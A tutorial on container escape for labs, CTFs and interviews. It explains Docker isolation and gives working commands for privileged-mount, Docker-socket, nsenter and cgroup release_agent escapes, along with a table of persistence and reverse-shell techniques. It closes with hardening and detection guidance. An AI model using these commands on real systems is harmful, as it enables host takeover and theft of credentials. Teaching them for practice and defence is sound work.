# Container Escape

> **Lab and CTF use only.** Everything on this page is for machines you own or are explicitly allowed to test: your own VM, CTFs, HackTheBox and TryHackMe rooms. Never run any of it against a system you don't have permission for.

## The big idea (no jargon)

Picture an apartment building.

- The **building** is the computer. That's the **host**.
- Each **apartment** is a **container**.
- Every apartment has walls and a locked door, so you can't see into your neighbor's place or walk into the building's control room.

A **container escape** means getting out of your apartment and into the control room.

It can happen in two ways:

1. **The builder left the door unlocked.** That's a misconfiguration. It is by far the most common way, and it's what we practice here.
2. **There's a crack in the wall.** That's a bug in the software (a CVE). It's rarer and more advanced.

So the real skill is **checking whether the door is locked**.

A container is just a normal Linux process with a restricted view of the host. It is **not** a VM. Escaping means getting out of those restrictions, and reaching the host or other containers' resources.

---

## 1. The isolation model

| Mechanism | What it restricts | What breaks if it's weak |
|---|---|---|
| **Namespaces** (pid, mnt, net, user, ipc, uts, cgroup) | What the process can *see* | Host processes, filesystem or network become visible |
| **cgroups** | What it can *consume* | Resource limits fail, and the cgroup filesystem becomes an attack vector |
| **Capabilities** | Which root powers it has | `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` and `CAP_DAC_READ_SEARCH` are near-root on the host |
| **seccomp** | Which syscalls it can call | Dangerous syscalls such as `mount`, `unshare` and `keyctl` become reachable |
| **AppArmor / SELinux** | File and process access policy | Mandatory access control is bypassed |
| **Shared kernel** | Nothing: all containers use the same kernel | Any kernel bug is a potential escape |

Most real escapes come from **configuration mistakes** (classes A to D below). Kernel and runtime CVEs make up the rest.

---

## 2. The main escape classes

**A. Privileged containers (`--privileged`)**
All capabilities, no seccomp, and access to the host's devices. From inside you can mount the host's disk (`/dev/sda1`) or abuse the cgroup `release_agent`. This is the most common finding in real assessments.

**B. A mounted Docker socket (`-v /var/run/docker.sock:/var/run/docker.sock`)**
Access to the socket is root on the host. You ask the daemon to start a new container with `/` mounted. No exploit needed, only the API.

**C. Dangerous mounts and namespaces**

- `hostPath` volumes (Kubernetes) mounting `/`, `/etc` or `/var/log`
- `--pid=host` makes host processes visible, and with `ptrace` or `nsenter` you can enter them
- `--net=host` exposes host-local services and the cloud metadata address
- Writable `/proc/sys`, `/sys`, or a writable `core_pattern`

**D. Excess capabilities**

- `CAP_SYS_ADMIN`: mount, cgroup tricks
- `CAP_SYS_PTRACE` plus the host PID namespace: inject into host processes
- `CAP_DAC_READ_SEARCH`: the "Shocker" attack uses `open_by_handle_at` to read host files
- `CAP_SYS_MODULE`: load a kernel module

**E. Runtime and kernel vulnerabilities (depend on patch level)**

- **CVE-2019-5736**: runc binary overwrite via `/proc/self/exe`
- **CVE-2024-21626** ("Leaky Vessels"): a runc leaked file descriptor gives a host filesystem path via `WORKDIR`
- **CVE-2022-0847** "Dirty Pipe" and **CVE-2022-0185**: kernel bugs reachable from inside a container
- **CVE-2022-0492**: cgroup v1 `release_agent` escape without privileges

**F. Orchestrator-level paths (Kubernetes)**
Over-permissive service account tokens, a kubelet API exposed on port 10250, and creating a privileged pod through RBAC abuse. These are often "escapes" that never touch the kernel.

---

## 3. Your safe lab

On a Mac, **Docker Desktop runs containers inside a hidden Linux VM**. When we "escape to the host", the host is *that VM*, not macOS and not your files. You can break things freely. The worst case is restarting Docker.

Open Docker Desktop and wait until the whale icon says "running".

> **Go one tiny step at a time.** Run each command yourself, look at the output, and only then read on. Errors teach the most.

### Step 1: walk into an apartment

```bash
docker run --rm -it alpine:3.20 sh
```

Your prompt changes to something like `/ #`. You're inside a container. Type:

```bash
whoami
```

It says `root`. That sounds scary, but inside the apartment you are the boss of the apartment only. The walls still hold, and that's what we're testing. Type `exit` to leave.

### Step 2: look out the window

A locked apartment has only a few windows. In Linux the "windows" are the files in `/dev`, which is the computer's hardware.

```bash
docker run --rm -it alpine:3.20 sh
ls /dev
```

You'll see about 15 boring names like `null`, `random` and `tty`: windows facing a brick wall. Remember how short that list is, then `exit`.

### Step 3: the unlocked apartment

Now the same command with one extra word, `--privileged`:

```bash
docker run --rm -it --privileged alpine:3.20 sh
ls /dev
```

This time the list is huge, with hundreds of names. Look for `vda`, `vda1` and `vdb` near the end. Those are the building's actual hard drives, and your apartment can see them.

### Step 4: compare the "locks"

Run this in the normal container and then in the privileged one:

```bash
grep -E 'CapEff|Seccomp' /proc/self/status
```

| Check | Normal container | `--privileged` container | What it means |
|---|---|---|---|
| `CapEff` | `00000000a80425fb` | `000001ffffffffff` | A bitmask of capabilities. Privileged has every bit set: full root powers. |
| `Seccomp` | `2` (filter active) | `0` (off) | The syscall filter is gone, so `mount` and other dangerous calls are open. |
| `/dev` | ~15 harmless entries | hundreds, including `vda`, `vda1` | Privileged exposes the host's raw disks. |

A weak container looks different from inside, and the check takes seconds. Raw block devices in `/dev`, `Seccomp: 0`, or a full `CapEff` all mean a likely escape.

### Lab A: the privileged escape

Inside a `--privileged` container:

```bash
mkdir /mnt/host
mount /dev/vda1 /mnt/host
ls /mnt/host
```

What just happened:

- `--privileged` put the VM's raw disk (`/dev/vda1`) in your container's `/dev`.
- It also gave you `CAP_SYS_ADMIN` and turned off seccomp, so the `mount` call was allowed.
- You mounted the host's disk into your container, so you can read and write it directly.

On Docker Desktop, `/dev/vda1` is the VM's *data* disk, so you'll see `docker/` and `containerd/` instead of `etc/`. It's still serious, because `docker/` holds every other container's layers and volumes. On a real Linux server, the same trick on the root disk gives you `/etc/shadow` and SSH keys.

Now the important part: run the same commands in a container **without** `--privileged`. The `mount` fails with `Operation not permitted`. That's the defense working.

### Lab B: the Docker socket escape

Back to the apartment building. The Docker socket is the **building manager's intercom**. Whoever holds it can say "build me a new apartment, and put the whole building's basement inside it." The manager obeys every request and never asks who is calling.

If someone leaves the intercom in your apartment, you don't break any walls. You just ask.

Build the apartment with the intercom left inside:

```bash
docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock alpine:3.20 sh
```

The `-v ... docker.sock` part is the mistake. Check it's there:

```bash
ls -l /var/run/docker.sock
```

You should see a line starting with `srw-rw----`. The leading `s` means it's a socket, the intercom. Stay inside, and ask the manager for a new container that owns the whole host:

```bash
apk add --no-cache docker-cli
docker run -v /:/host --rm -it alpine chroot /host sh
```

`-v /:/host` mounts the host's entire filesystem, and `chroot /host` makes it your root. You're now root on the "host" (on a Mac, the Docker VM). No exploit was involved, only the API.

No CLI available? Talk to the API directly:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
```

---

## 4. The method for CTFs and interviews

Enumerate first, then pick the technique that matches what you find. Don't throw random exploits.

### Phase 1: enumerate (about 60 seconds)

```bash
id; hostname                          # in a container, the hostname is often a hash
cat /proc/1/cgroup; ls -la /.dockerenv
grep -E 'CapEff|Seccomp' /proc/self/status
capsh --decode=<CapEff value>         # turns the hex into names (needs libcap)
ls /dev | head -50                    # lots of devices means privileged
ls -l /var/run/docker.sock            # is the Docker socket mounted?
mount | grep -vE 'proc|sysfs|cgroup|devpts|mqueue|tmpfs'   # suspicious host mounts
ps aux | wc -l                        # hundreds of processes means the host PID namespace
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null           # exists means cgroup v2
env; ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null   # Kubernetes?
```

Tools like **deepce.sh**, **CDK**, **amicontained** and **linpeas** automate all of this. In an interview, say you'd use them, but that you know what they check.

### Phase 2: match the finding to a technique

**Finding 1: the Docker socket is mounted** (the most common CTF win)
Covered in Lab B above: ask the daemon for a container with `/` mounted. The flag is usually at `/host/root/flag.txt`.

**Finding 2: a privileged container** (`CapEff: 000001ffffffffff`, `Seccomp: 0`)
The host's disks are visible in `/dev`, so mount one:

```bash
fdisk -l                   # find the host disk, e.g. /dev/sda1, /dev/vda1, /dev/nvme0n1p1
mkdir /mnt/h && mount /dev/sda1 /mnt/h
ls /mnt/h/root             # host's root directory
chroot /mnt/h sh           # now you're on the host's filesystem
```

On a real server, mount the disk that holds `/etc`, then look for `etc/shadow` or SSH keys in `root/.ssh`.

**Finding 3: the host PID namespace plus a strong capability** (`--pid=host`, `CAP_SYS_PTRACE` or `CAP_SYS_ADMIN`)
`ps aux` shows `systemd`, `sshd` and so on. Enter PID 1's namespaces:

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- sh
```

You're now inside the host's namespaces: a real host shell. Clean and quick.

**Finding 4: `CAP_SYS_ADMIN` without the full privileged set** (the cgroup v1 `release_agent` trick)
This is the classic PoC from Felix Wilhelm, and a very common interview question:

```bash
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg   # or another controller, e.g. memory
mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cg/release_agent
printf '#!/bin/sh\nid > %s/out\n' "$host_path" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"   # the process joins the cgroup and exits
cat /out                                      # the command ran on the host
```

The idea: the kernel runs the `release_agent` program **as host root** when a cgroup empties. You point it at a script you wrote. It only works on **cgroup v1**, so on modern systems with cgroup v2 (including Docker Desktop today) it fails. That's a good fact to drop in an interview.

**Finding 5: dangerous mounts or capabilities**

| You see | Try |
|---|---|
| Host `/` or `/etc` mounted writable | Add your SSH key to `/host/root/.ssh/authorized_keys`, or add a root user to `/host/etc/passwd` |
| `CAP_DAC_READ_SEARCH` | The "Shocker" exploit reads any host file via `open_by_handle_at` |
| `CAP_SYS_MODULE` | Load a kernel module that spawns a reverse shell |
| Writable `/proc/sys/kernel/core_pattern` | Set it to `\|/path/to/script`, then crash a process; the kernel runs it on the host |
| Kubernetes service account token present | `kubectl --token=... auth can-i --list`; if you can create pods, create a privileged pod with `hostPath: /` |

**Finding 6: nothing misconfigured**
Check the kernel and runtime versions (`uname -r`, and `runc --version` if available) and match them against known CVEs:

- runc < 1.1.12: **CVE-2024-21626** (Leaky Vessels)
- runc < 1.0-rc6: **CVE-2019-5736**
- Kernel 5.8 to 5.16: **CVE-2022-0847** (Dirty Pipe)

Search the exact version on Exploit-DB or GitHub. In CTFs, an old base image such as `FROM ubuntu:16.04` is usually a hint that this is the path.

### Phase 3: the one-minute interview answer

> "I'd start by enumerating what the container can actually do: capabilities, seccomp, mounts and namespaces. Containers share the host kernel, so an escape is usually a misconfiguration: a privileged flag, a mounted Docker socket, a host PID namespace, or an excessive capability like SYS_ADMIN. If all of those are locked down, I'd look at the runtime and kernel versions for known CVEs like Leaky Vessels or Dirty Pipe. For defenders, the mitigations are dropping all capabilities, running as non-root with user namespaces, keeping the default seccomp and AppArmor profiles, never mounting the socket, and using gVisor or Kata for untrusted workloads."

That answer shows you know both the attack and the fix, which is what interviewers want.

---

## 5. Defense: what to harden

- Don't use `--privileged`, and don't mount the Docker socket. Prefer **rootless Docker** or **Podman**.
- Drop everything and add back only what's needed: `--cap-drop=ALL`
- Keep the default **seccomp** profile, and enable **AppArmor** or **SELinux**
- Set `no-new-privileges`, use a **read-only root filesystem**, and run as **non-root**
- Enable **user namespaces**, so container root isn't host root
- In Kubernetes: enforce **Pod Security Standards (Restricted)**, block `hostPath`, and set `automountServiceAccountToken: false`
- Patch the kernel and the runtime. For untrusted code, use **gVisor** or **Kata / Firecracker**, which isolate with a separate kernel
- Detect with **Falco** or **Tetragon**: look for mounts from containers, `nsenter`, and writes to `release_agent`

**Lab C: watch the defenses win.** Re-run both labs hardened:

```bash
docker run --rm -it --cap-drop=ALL --security-opt no-new-privileges --read-only alpine:3.20 sh
```

Try the `mount` from Lab A and try to reach the host. Nothing works, and that's the point.

---

## 6. How to practice (legally)

- Your own Docker Desktop VM, with the labs above. Run a `--privileged` container, then one with the socket mounted. Escape each, then fix it.
- **TryHackMe**: the "Docker Rodeo" and "Container Vulnerabilities" rooms.
- **HackTheBox**: machines tagged "Docker" with container pivots.
- **Kubernetes Goat** and Bishop Fox's **Bad Pods** for Kubernetes.
- **HackTricks**' container section, for structured notes.
- Read the write-ups for CVE-2019-5736 and CVE-2024-21626. Seeing *why* they worked teaches more than copying a payload.

### Suggested learning order

1. Namespaces and cgroups by hand (`unshare`, `nsenter`, `/sys/fs/cgroup`)
2. Capabilities (`capsh`, `man capabilities`)
3. The misconfiguration escapes (B, A, C above) in a lab
4. A CVE reproduction on a deliberately outdated VM
5. Hardening and detection, so you can speak to both sides
